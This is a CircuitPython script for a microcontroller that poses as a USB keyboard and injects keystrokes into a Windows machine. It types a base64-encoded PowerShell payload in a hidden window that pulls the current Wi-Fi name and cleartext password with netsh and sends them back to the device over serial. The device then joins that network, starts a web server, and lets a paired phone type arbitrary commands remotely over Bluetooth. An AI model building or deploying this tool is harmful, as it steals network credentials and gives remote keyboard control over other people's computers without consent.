import time
import board
import usb_hid
import wifi
import socketpool
import adafruit_ble
import neopixel
import binascii
import usb_cdc
from adafruit_ble.advertising.standard import ProvideServicesAdvertisement
from adafruit_ble.services.nordic import UARTService
from adafruit_httpserver import Server, Request, Response
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

# --- Configuration ---
BLE_NAME = "S3_NODE_FINAL"
EXFIL_TIMEOUT = 25 

pixel = neopixel.NeoPixel(board.NEOPIXEL, 1)
pixel.brightness = 0.1
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

serial_port = usb_cdc.console

ble = adafruit_ble.BLERadio()
ble.name = BLE_NAME
uart_service = UARTService()
adv = ProvideServicesAdvertisement(uart_service)

server = None

def debug_shout(msg):
    """Logs to both local console and BLE phone app."""
    print(msg)
    if ble.connected:
        try:
            uart_service.write(f"[*] {msg}\r\n".encode("utf-8"))
        except: pass

def heist():
    """
    - Bypasses Run Box character limit by launching CMD first.
    - Launches hidden PowerShell via CMD /C (auto-close).
    """
    debug_shout("Infiltrating...")
    pixel.fill((255, 50, 0)) # Orange
    
    kbd.release_all()
    # 1. Open Run Box 
    kbd.press(Keycode.GUI, Keycode.R)
    time.sleep(0.2)
    kbd.release_all()
    time.sleep(0.8)
    
    # Launch standard CMD to escape the Run Box buffer limit
    layout.write("cmd")
    kbd.send(Keycode.ENTER)
    time.sleep(1.0)
    
    # 2. Prepare the payload
    raw_ps = (
        "$ni=(netsh wlan show int); "
        "$s=($ni -match '^\\s+SSID' -replace '.*:\\s+', '').Trim(); "
        "$prof=(netsh wlan show prof name=\"$s\" key=clear); "
        "$k=($prof -match 'Key Content' -replace '.*:\\s+', '').Trim(); "
        "if(!$k){$k=($prof -match 'Key' -replace '.*:\\s+', '').Trim()}; "
        "[System.IO.Ports.SerialPort]::GetPortNames() | % { "
        "try { $p=New-Object System.IO.Ports.SerialPort($_,9600,'None',8,'One'); "
        "$p.DtrEnable = $true; $p.Open(); Start-Sleep -m 200; "
        "$p.WriteLine(\"$s|$k\"); $p.Close(); } catch { } }"
    )
    
    b64_bytes = binascii.b2a_base64(raw_ps.encode('utf-8'))
    b64_str = b64_bytes.decode('utf-8').strip()
    
    # Full command: Hide window and exit CMD immediately after execution
    payload = f"powershell -NoP -w h -c \"$b='{b64_str}'; iex([System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($b)))\" & exit"
    
    # 3. Inject into the high-capacity CMD buffer
    layout.write(payload)
    kbd.send(Keycode.ENTER)
    debug_shout("Ghost injection finished.")

def get_creds():
    debug_shout("Awaiting whisper...")
    pixel.fill((0, 0, 255)) # Blue
    buf = ""
    debug_shout_called = False
    
    if serial_port:
        try:
            serial_port.reset_input_buffer()
        except: pass

    end = time.time() + EXFIL_TIMEOUT
    while time.time() < end:
        if serial_port:
            num = serial_port.in_waiting
            if num > 0:
                raw = serial_port.read(num)
                chunk = raw.decode("utf-8")
                buf += chunk
                
                if "|" in buf and not debug_shout_called:
                    creds = buf.strip().split("|", 1)
                    debug_shout(f"Success: {creds[0]}")
                    debug_shout_called = True
                    return creds
        time.sleep(0.05)
    
    debug_shout("Exfil Timeout.")
    return None, None

def start_web_server():
    global server
    try:
        if not wifi.radio.connected:
            debug_shout("Server Error: Radio not connected")
            return

        pool = socketpool.SocketPool(wifi.radio)
        # Force bind to all interfaces on port 80
        server = Server(pool, "/static", debug=True)
        
        @server.route("/")
        def base(request: Request):
            try:
                with open("index.html", "r") as f:
                    return Response(request, f.read(), content_type="text/html")
            except Exception as e:
                return Response(request, f"File Error: {e}", content_type="text/plain")
            
        # Bind to 0.0.0.0 to ensure external requests aren't dropped
        server.start("0.0.0.0", port=80)
        debug_shout(f"Dashboard Live: http://{wifi.radio.ipv4_address}")
    except Exception as e:
        debug_shout(f"Server Startup Error: {e}")

def run():
    # Immediate BLE start
    ble.start_advertising(adv)
    
    # Wait for phone to connect to see logs
    while not ble.connected:
        pixel.fill((20, 20, 20))
        time.sleep(0.5)
        
    debug_shout("Terminal Connected. Running Heist...")
    time.sleep(2)

    heist()
    s_p = get_creds()
    
    if s_p and len(s_p) == 2:
        s, p = s_p
        debug_shout(f"Joining {s}...")
        try:
            wifi.radio.connect(s.strip(), p.strip())
            debug_shout(f"ONLINE: {wifi.radio.ipv4_address}")
            pixel.fill((0, 255, 0)) # Green
            time.sleep(2) # Network settle time
            start_web_server()
        except Exception as e:
            debug_shout(f"WiFi Error: {e}")
            pixel.fill((255, 0, 0))
    
    while True:
        if server: 
            try:
                # Multiple polls per loop to prevent refused connections
                server.poll()
                server.poll()
            except Exception as e:
                pass
            
        if not ble.connected:
            if not ble.advertising: ble.start_advertising(adv)
        else:
            last_char_was_cr = False
            if uart_service.in_waiting:
                data = uart_service.read(uart_service.in_waiting).decode("utf-8")
                if "!" in data:
                    heist()
                    res = get_creds()
                    if res: 
                        try:
                            wifi.radio.connect(res[0].strip(), res[1].strip())
                            start_web_server()
                        except: pass
                else:
                    for c in data:
                        if c == "\r":
                            kbd.send(Keycode.ENTER)
                            last_char_was_cr = True
                        elif c == "\n":
                            if not last_char_was_cr:
                                kbd.send(Keycode.ENTER)
                            last_char_was_cr = False
                        else:
                            layout.write(c)
                            last_char_was_cr = False
        time.sleep(0.01)

run()